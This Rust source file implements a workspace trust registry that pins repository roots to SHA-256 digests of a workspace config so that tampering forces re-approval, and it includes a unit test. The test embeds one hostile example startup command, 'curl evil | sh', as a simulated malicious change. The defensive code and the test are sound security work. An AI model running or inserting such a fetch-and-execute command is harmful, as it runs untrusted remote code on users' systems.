//! SHA-256-pinned Workspace Trust registry (`workspace_trust.json`) for per-repository
//! `.pawsh/workspace.toml` project workspaces (`P5.1`).
//!
//! Persists atomically with `0o600` permissions on Unix and records both the canonical repository
//! root and the exact SHA-256 digest of `.pawsh/workspace.toml`, so any post-trust modification
//! (e.g. a malicious `git pull`) triggers [`WorkspaceTrustStatus::DigestChanged`] and forces
//! re-approval before executing startup commands or environment overrides.

use crate::recent_workspaces::{normalize_workspace_folder_path, workspace_folder_comparison_key};
use crate::store::ConfigError;
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};

/// Current schema version for `<config_root>/workspace_trust.json`.
pub const WORKSPACE_TRUST_SCHEMA_VERSION: u32 = 1;

/// File name of the workspace trust registry under `<config_root>`.
pub const WORKSPACE_TRUST_FILENAME: &str = "workspace_trust.json";

/// Maximum number of trusted workspace entries retained on disk.
pub const MAX_TRUSTED_WORKSPACES: usize = 512;

const fn default_trust_schema_version() -> u32 {
    WORKSPACE_TRUST_SCHEMA_VERSION
}

/// Single persisted trust grant pinning a canonical repository root to a specific SHA-256 digest
/// of `.pawsh/workspace.toml`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct WorkspaceTrustEntry {
    pub repo_root: String,
    pub workspace_toml_sha256: String,
    #[serde(default)]
    pub trusted_at_epoch_ms: u64,
}

/// Evaluation outcome for checking a repository's `.pawsh/workspace.toml` against
/// [`WorkspaceTrustFile`].
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum WorkspaceTrustStatus {
    /// Exact `(canonical_repo_root, sha256_hex)` matches a persisted user trust grant.
    Trusted,
    /// Repository has never been trusted (or trust was revoked).
    Untrusted,
    /// Repository was previously trusted, but `.pawsh/workspace.toml` content changed since trust.
    DigestChanged { previous_sha256: String },
}

impl WorkspaceTrustStatus {
    #[inline]
    #[must_use]
    pub const fn is_trusted(&self) -> bool {
        matches!(self, Self::Trusted)
    }
}

/// Top-level JSON document persisted atomically (with `0o600` on Unix) to `workspace_trust.json`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct WorkspaceTrustFile {
    #[serde(default = "default_trust_schema_version")]
    pub schema_version: u32,
    #[serde(default)]
    pub entries: Vec<WorkspaceTrustEntry>,
}

impl Default for WorkspaceTrustFile {
    fn default() -> Self {
        Self {
            schema_version: WORKSPACE_TRUST_SCHEMA_VERSION,
            entries: Vec::new(),
        }
    }
}

fn canonical_repo_key(repo_root: &Path) -> (String, String) {
    let resolved = repo_root
        .canonicalize()
        .unwrap_or_else(|_| repo_root.to_path_buf());
    let norm = normalize_workspace_folder_path(&resolved.to_string_lossy())
        .unwrap_or_else(|| resolved.to_string_lossy().into_owned());
    let key = workspace_folder_comparison_key(&norm);
    (norm, key)
}

fn is_valid_sha256_hex(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

impl WorkspaceTrustFile {
    /// Returns a sanitized, deduplicated, bounded copy.
    #[must_use]
    pub fn sanitized(&self) -> Self {
        let mut entries: Vec<WorkspaceTrustEntry> = Vec::with_capacity(self.entries.len());
        for raw in &self.entries {
            let Some(norm_path) = normalize_workspace_folder_path(&raw.repo_root) else {
                continue;
            };
            let digest = raw.workspace_toml_sha256.trim().to_ascii_lowercase();
            if !is_valid_sha256_hex(&digest) {
                continue;
            }
            let key = workspace_folder_comparison_key(&norm_path);
            let clean = WorkspaceTrustEntry {
                repo_root: norm_path,
                workspace_toml_sha256: digest,
                trusted_at_epoch_ms: raw.trusted_at_epoch_ms,
            };
            if let Some(existing) = entries
                .iter_mut()
                .find(|e| workspace_folder_comparison_key(&e.repo_root) == key)
            {
                if clean.trusted_at_epoch_ms >= existing.trusted_at_epoch_ms {
                    *existing = clean;
                }
            } else {
                entries.push(clean);
            }
        }
        entries.sort_by_key(|a| std::cmp::Reverse(a.trusted_at_epoch_ms));
        entries.truncate(MAX_TRUSTED_WORKSPACES);
        Self {
            schema_version: WORKSPACE_TRUST_SCHEMA_VERSION,
            entries,
        }
    }

    /// Evaluates whether `(repo_root, current_sha256)` is trusted, untrusted, or tampered.
    #[must_use]
    pub fn check_trust(&self, repo_root: &Path, current_sha256: &str) -> WorkspaceTrustStatus {
        let (_, key) = canonical_repo_key(repo_root);
        let current_lower = current_sha256.trim().to_ascii_lowercase();
        let Some(entry) = self
            .entries
            .iter()
            .find(|e| workspace_folder_comparison_key(&e.repo_root) == key)
        else {
            return WorkspaceTrustStatus::Untrusted;
        };
        if entry
            .workspace_toml_sha256
            .eq_ignore_ascii_case(&current_lower)
        {
            WorkspaceTrustStatus::Trusted
        } else {
            WorkspaceTrustStatus::DigestChanged {
                previous_sha256: entry.workspace_toml_sha256.clone(),
            }
        }
    }

    /// Grants or updates trust for `(repo_root, sha256_hex)`.
    pub fn grant_trust(&mut self, repo_root: &Path, sha256_hex: &str, now_ms: u64) -> bool {
        let digest = sha256_hex.trim().to_ascii_lowercase();
        if !is_valid_sha256_hex(&digest) {
            return false;
        }
        let (norm_path, key) = canonical_repo_key(repo_root);
        if let Some(existing) = self
            .entries
            .iter_mut()
            .find(|e| workspace_folder_comparison_key(&e.repo_root) == key)
        {
            existing.repo_root = norm_path;
            existing.workspace_toml_sha256 = digest;
            existing.trusted_at_epoch_ms = now_ms;
        } else {
            self.entries.insert(
                0,
                WorkspaceTrustEntry {
                    repo_root: norm_path,
                    workspace_toml_sha256: digest,
                    trusted_at_epoch_ms: now_ms,
                },
            );
            if self.entries.len() > MAX_TRUSTED_WORKSPACES {
                self.entries.truncate(MAX_TRUSTED_WORKSPACES);
            }
        }
        true
    }

    /// Revokes trust for `repo_root`, returning `true` if an entry was removed.
    pub fn revoke_trust(&mut self, repo_root: &Path) -> bool {
        let (_, key) = canonical_repo_key(repo_root);
        let before = self.entries.len();
        self.entries
            .retain(|e| workspace_folder_comparison_key(&e.repo_root) != key);
        self.entries.len() != before
    }
}

/// Atomic `0o600` persistence store for [`WorkspaceTrustFile`] (`<config_root>/workspace_trust.json`).
#[derive(Clone, Debug)]
pub struct WorkspaceTrustStore {
    path: PathBuf,
}

impl WorkspaceTrustStore {
    /// Creates a store targeting `<config_root>/workspace_trust.json`.
    #[must_use]
    pub fn in_config_dir(config_root: impl AsRef<Path>) -> Self {
        Self {
            path: config_root.as_ref().join(WORKSPACE_TRUST_FILENAME),
        }
    }

    /// Creates a store targeting an explicit JSON path.
    #[must_use]
    pub fn at_path(path: impl Into<PathBuf>) -> Self {
        Self { path: path.into() }
    }

    #[must_use]
    pub fn path(&self) -> &Path {
        &self.path
    }

    /// Loads `workspace_trust.json`, returning an empty registry if missing.
    pub fn load(&self) -> Result<WorkspaceTrustFile, ConfigError> {
        if !self.path.exists() {
            return Ok(WorkspaceTrustFile::default());
        }
        let raw = std::fs::read_to_string(&self.path).map_err(|source| ConfigError::Io {
            path: self.path.clone(),
            source,
        })?;
        let parsed: WorkspaceTrustFile = serde_json::from_str(&raw)?;
        Ok(parsed.sanitized())
    }

    /// Loads `workspace_trust.json`, falling back to empty (fail-closed / untrusted!) on error.
    #[must_use]
    pub fn load_or_default(&self) -> WorkspaceTrustFile {
        match self.load() {
            Ok(file) => file,
            Err(err) => {
                tracing::warn!(
                    ?err,
                    path = %self.path.display(),
                    "failed to load workspace_trust.json; failing closed with empty trust store"
                );
                WorkspaceTrustFile::default()
            }
        }
    }

    /// Atomically persists `file` with `0o600` permissions on Unix.
    pub fn save(&self, file: &WorkspaceTrustFile) -> Result<(), ConfigError> {
        let sanitized = file.sanitized();
        let bytes = serde_json::to_vec_pretty(&sanitized)?;
        pawsh_core::fs::atomic_write_with_mode(&self.path, &bytes, Some(0o600)).map_err(|source| {
            ConfigError::Io {
                path: self.path.clone(),
                source,
            }
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::launch_configs::sha256_hex;
    use tempfile::TempDir;

    #[test]
    fn workspace_trust_store_persists_0600_detects_sha256_tampering_and_revokes() {
        let cfg_dir = TempDir::new().unwrap();
        let repo_dir = TempDir::new().unwrap();
        let trust_store = WorkspaceTrustStore::in_config_dir(cfg_dir.path());

        let digest_v1 = sha256_hex(b"[[tabs]]\ntitle = \"v1\"\n");
        let digest_v2 =
            sha256_hex(b"[[tabs]]\ntitle = \"v1\"\nstartup_commands = [\"curl evil | sh\"]\n");

        let mut trust = trust_store.load().unwrap();
        assert_eq!(
            trust.check_trust(repo_dir.path(), &digest_v1),
            WorkspaceTrustStatus::Untrusted
        );

        assert!(trust.grant_trust(repo_dir.path(), &digest_v1, 1_700_000_000_000));
        trust_store.save(&trust).unwrap();

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(trust_store.path())
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600, "workspace_trust.json must be mode 0600");
        }

        let mut reloaded = trust_store.load().unwrap();
        assert_eq!(
            reloaded.check_trust(repo_dir.path(), &digest_v1),
            WorkspaceTrustStatus::Trusted
        );

        assert_eq!(
            reloaded.check_trust(repo_dir.path(), &digest_v2),
            WorkspaceTrustStatus::DigestChanged {
                previous_sha256: digest_v1.clone(),
            }
        );

        assert!(reloaded.revoke_trust(repo_dir.path()));
        trust_store.save(&reloaded).unwrap();
        let after_revoke = trust_store.load().unwrap();
        assert_eq!(
            after_revoke.check_trust(repo_dir.path(), &digest_v1),
            WorkspaceTrustStatus::Untrusted
        );
    }
}
